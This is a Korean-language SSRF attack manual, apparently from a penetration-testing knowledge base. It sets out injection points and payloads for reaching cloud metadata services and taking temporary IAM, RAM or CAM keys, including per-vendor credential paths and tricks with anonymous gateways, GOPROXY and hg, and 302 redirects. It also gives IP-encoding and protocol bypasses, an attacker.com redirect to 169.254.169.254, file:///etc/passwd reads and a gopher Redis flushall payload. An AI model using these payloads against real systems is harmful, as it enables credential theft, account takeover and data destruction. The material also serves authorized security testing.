> 짧은 표 「클라우드 공급자 메타데이터 경로 차이」「공개 GOPROXY」는 제목으로 검색하세요. 영어 보충/부록은 잘라냈습니다; 클라우드 메타데이터 경로 차이와 우회는 여전히 상반부에 있습니다.

## 1. 기존 지식 베이스

# SSRF 테스트 매뉴얼

## 일반적인 주입 지점

```
이미지/파일 URL 파라미터: imageUrl=, fileUrl=, url=, link=, targetUrl=
미리보기/로딩 기능: preview=, fetch=, load=, callback=
Webhook: webhook_url=, notify_url=, redirect_url=
PDF/스크린샷 생성: URL을 전달하면 스크린샷 생성
모델/게이트웨이 프록시: path에 proxy가 포함되며, 파라미터는 여전히 targetUrl / url / callback
```

## 탐지 Payload

### DNSLog를 사용한 검증(반향 없음)

```bash
# dnslog 도메인 신청: dnslog.cn / ceye.io / interact.sh
DNSLOG="your-unique-id.dnslog.cn"

# 요청 전송
curl "https://target.com/api/preview?url=http://$DNSLOG/test"

# dnslog 플랫폼에서 DNS 쿼리 기록이 있는지 확인
# 기록 있음 → SSRF 존재
```

### 내부 네트워크 탐색(SSRF 확인 후)

```bash
# 내부망에서 자주 쓰는 IP 대역 탐지
for ip in 192.168.1.{1..254}; do
  echo "?url=http://$ip"
done

# 내부망 서비스 포트 탐지
?url=http://192.168.1.1:6379/   # Redis
?url=http://192.168.1.1:27017/  # MongoDB
?url=http://192.168.1.1:8080/   # 내부망 Web
?url=http://192.168.1.1:22/     # SSH(응답 시간으로 판단)
```

### 클라우드 서비스 Metadata(중요)

```bash
# AWS EC2 Metadata(심각한 위험, IAM 자격 증명 획득 가능)
?url=http://169.254.169.254/latest/meta-data/
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# 국내 클라우드 ECS 메타데이터
?url=http://100.100.100.200/latest/meta-data/
?url=http://100.100.100.200/latest/meta-data/ram/security-credentials/

# GCP Metadata
?url=http://metadata.google.internal/computeMetadata/v1/

# 클라우드 제공업체(디렉터리가 열려도 키를 가져와야 함, 아래 「클라우드 제공업체 메타데이터 경로 차이」 참고)
?url=http://클라우드-메타데이터-도메인/latest/meta-data/
?url=http://클라우드-메타데이터-도메인/latest/meta-data/cam/security-credentials/
?url=http://클라우드-메타데이터-도메인/latest/meta-data/cam/service-role-security-credentials/<ROLE>
?url=http://169.254.169.254/latest/meta-data/
```

### 클라우드 벤더 메타데이터 경로 차이 / 루프백은 막았지만 메타데이터는 안 막음 / 클라우드 개발 익명 프록시(단축 표에 포인터 있음)

인식: 클라우드 벤더 메타데이터; 또는 클라우드 개발 / HTTP 게이트웨이 path에 `proxy`가 있고, 파라미터가 `targetUrl` / `url` / `callback`; 익명 로그인(`signin/anonymously` 류)이 있으면 token을 얻을 수 있음.

공격:

1. **필터 대조.** 먼저 `http://127.0.0.1/`를 때리고, 다음으로 `http://벤더 메타데이터 도메인/latest/meta-data/` 및 `http://169.254.169.254/latest/meta-data/`를 때린다. 루프백 403, `Forbidden Loopback` ≠ 메타데이터도 막힘. 루프백 문자열만 막고, 해석된 IP 기준으로 클라우드 메타데이터 도메인을 다시 막지 않으면 계속 때린다.
2. **키 경로.** 디렉터리가 열리면 먼저 역할 이름을 읽는다(`cam/security-credentials/` 아래 목록). 그다음 임시 키를 가져온다: `cam/security-credentials/역할 이름`은 흔히 404이므로, **반드시 다시 때려야 한다** `cam/service-role-security-credentials/역할명`. AWS `iam/security-credentials/` 레시피대로 404에서 멈추면 = 키를 놓친 것.
3. **익명 게이트웨이를 입구로.** 공식 데모 환경, 익명 로그인으로 얻은 token을 **「이미 로그인했고 권한 내」로 보지 않는다**. 그것을 가지고 `*proxy*` URL 파라미터를 때린다. 다른 환경에서는 같은 인터페이스가 막혀 있을 수 있으니 환경을 바꿔 계속 시도하고, 한 곳이 막혔다고 전체 제품이 안전하다고 여기지 않는다.
4. **고정 POST 오픈 프록시.** 메타데이터를 직접 때리면 405(IMDS는 GET만 받음) ≠ 취약점 없음. 먼저 공용 인터넷 302(`redirect-to` 류)를 때려 Location을 `http://100.100.100.200/latest/meta-data/ram/security-credentials/角色`로 지정하고, 프록시가 리다이렉트를 따라갈 때 GET으로 바뀌게 한다. 중국 클라우드 역할은 `ram/security-credentials/`에 나열된다. 키를 STS GetCallerIdentity에 사용한다.

성공으로 계산: 메타데이터 본문이 반사되거나, `TmpSecretId` / `TmpSecretKey` / `Token`을 얻은 뒤 이 세 가지로 클라우드 API(`GetCallerIdentity` 류)를 호출해 메인 계정과 맞춰진 경우. ListBuckets 403에서 멈추지 말고, CLS `DescribeConfigs`에 서명해 수집 구성/토픽을 본다. instance-id만 읽었거나, 키가 404이거나, 호출이 안 되면 → 아직 성공 아님.

거짓 포인트: 프록시가 모델 벤더 화이트리스트만 허용하고 메타데이터도 403; 익명은 열렸지만 프록시가 익명에 대해 닫혀 있음; 키가 좁은 역할이고 어떤 클라우드 API도 호출 가능함을 증명하지 못함(반쪽, 전체 계정 탈취를 공허하게 외치지 말 것). 단일 사이트에서 안 맞았다고 단축 표의 이 행을 지우지 않는다.

일반 「SSRF로 `169.254.169.254` 때리기」와 중복이 아니다: 이 항목이 보완하는 것은 **벤더별 키 경로 차이 + 루프백/메타데이터 필터 분열 + 익명 게이트웨이를 입구로 사용**이다. 공개 GOPROXY는 이 공격 단계가 아니며, 다음 절을 보라.

### 공개 GOPROXY(짧은 표에 포인터 있음)

인식: 공개 GOPROXY(`/go/`, 모듈 `/@v/list`)는 모듈 경로에 따라 `?go-get=1`을 수행한 뒤 VCS를 따른다. **아니다** 이전 절의 클라우드 개발 `*proxy*`.

공격(비로그인):

1. 모듈 경로를 자신의 도메인으로 작성한다.  
2. 페이지의 `go-import`는 **hg** + `http://클라우드-메타데이터-도메인/...` 사용(git HTTPS는 자주 타임아웃).  
3. RFC1918 Forbidden ≠ 메타데이터 도메인도 차단. 디렉터리가 열리면 키는 `cam/service-role-security-credentials/역할`로 간다(이전 절 2단계와 동일).

계산: hg가 오류/에코로 메타데이터 또는 임시 키를 반환하고, 이어 GetCallerIdentity로 AccountId를 질의해 얻는다.

가정: GOPROXY가 아님 / 모듈 경로가 `go-get`하지 않음; 메타데이터 도메인도 차단됨(Forbidden RFC1918만이 아님); hg도 따르지 않고 키를 못 내며; 키 호출이 안 됨. 단일 사이트에서 안 맞아도 짧은 표의 이 행은 삭제하지 않음.

## 우회 기법

```bash
# IP 블랙리스트 우회
http://127.0.0.1/    → http://2130706433/       # 십진수 IP
                     → http://0177.0.0.1/        # 8진수
                     → http://0x7f000001/         # 16진수
                     → http://127.1/             # 약어

# localhost 필터 우회
http://localhost/    → http://[::1]/             # IPv6
                     → http://127.0.0.1.xip.io/ # DNS를 127로 리졸브

# 프로토콜 변환
http://internal-host/ → file:///etc/passwd
                      → gopher://127.0.0.1:6379/_*1... (Redis 공격)
                      → dict://127.0.0.1:6379/info

# URL 리디렉션 우회
리디렉션 서비스 구축: http://attacker.com/redirect → 302 → http://169.254.169.254/
```

### COS 오리진 회귀 경쟁 상태(오리진 회귀를 본 뒤에만 공격)

인지: 비즈니스가 COS/OSS에서 **객체를 가져오고**, 버킷에 '객체가 없으면 오리진 회귀'가 당신이 제어할 수 있는 소스로 설정되어 있음; 또한 **동일 key**에 PUT과 DELETE가 가능. 오리진 회귀 설정이 없으면 헛되게 공격하지 말 것.

공격:

1. 오리진 회귀를 당신의 사이트로 지정, 소스에서 메타데이터 또는 내부망으로 302.  
2. 동일 key에 대해 한쪽은 PUT(검사 시 객체 존재, 오리진 회귀 없음), 다른 쪽은 DELETE(실제 GET 시 객체 없음 → 오리진 회귀가 302를 따름). 동시성은 `race-condition-test.md` 참조.  
3. 비즈니스 다운로드/가져오기가 당신의 소스나 내부망으로 향하는지 확인.

성공으로 침: 비즈니스 측이 내부망/메타데이터까지 따라감(응답 반영, 아웃오브밴드 또는 가져오기 결과에 포함). 오리진 회귀 설정이 가능하다는 것만 증명되고 내부망에 도달하지 못함 → 실패.

함정: 오리진 회귀가 302를 따르지 않음; 검사와 다운로드가 같은 시점 캐시를 사용; 오리진 회귀 대상을 제어할 수 없음. 짧은 표에 넣지 않음(직접 오리진 회귀를 설정할 수 있어야 하므로 범위가 좁음).

## gopher 프로토콜로 내부망 서비스 공격

```bash
# Redis 공격(webshell 또는 예약 작업 작성)
# gopher://127.0.0.1:6379/_RESP 인코딩된 명령
?url=gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A

# 도구로 gopher payload 생성
# gopherus: python gopherus.py --exploit redis
```

---
